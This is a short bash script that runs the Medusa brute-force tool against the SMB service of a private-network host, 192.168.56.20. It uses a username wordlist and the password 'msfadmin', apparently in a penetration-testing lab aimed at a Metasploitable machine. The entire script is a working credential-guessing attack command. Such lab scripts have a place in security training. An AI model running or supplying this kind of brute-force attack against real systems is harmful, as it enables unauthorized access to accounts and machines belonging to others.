#!/bin/bash

TARGET="192.168.56.20"
USERS="../wordlists/smb_users.txt"

medusa -h $TARGET -U $USERS -p msfadmin -M smbnt
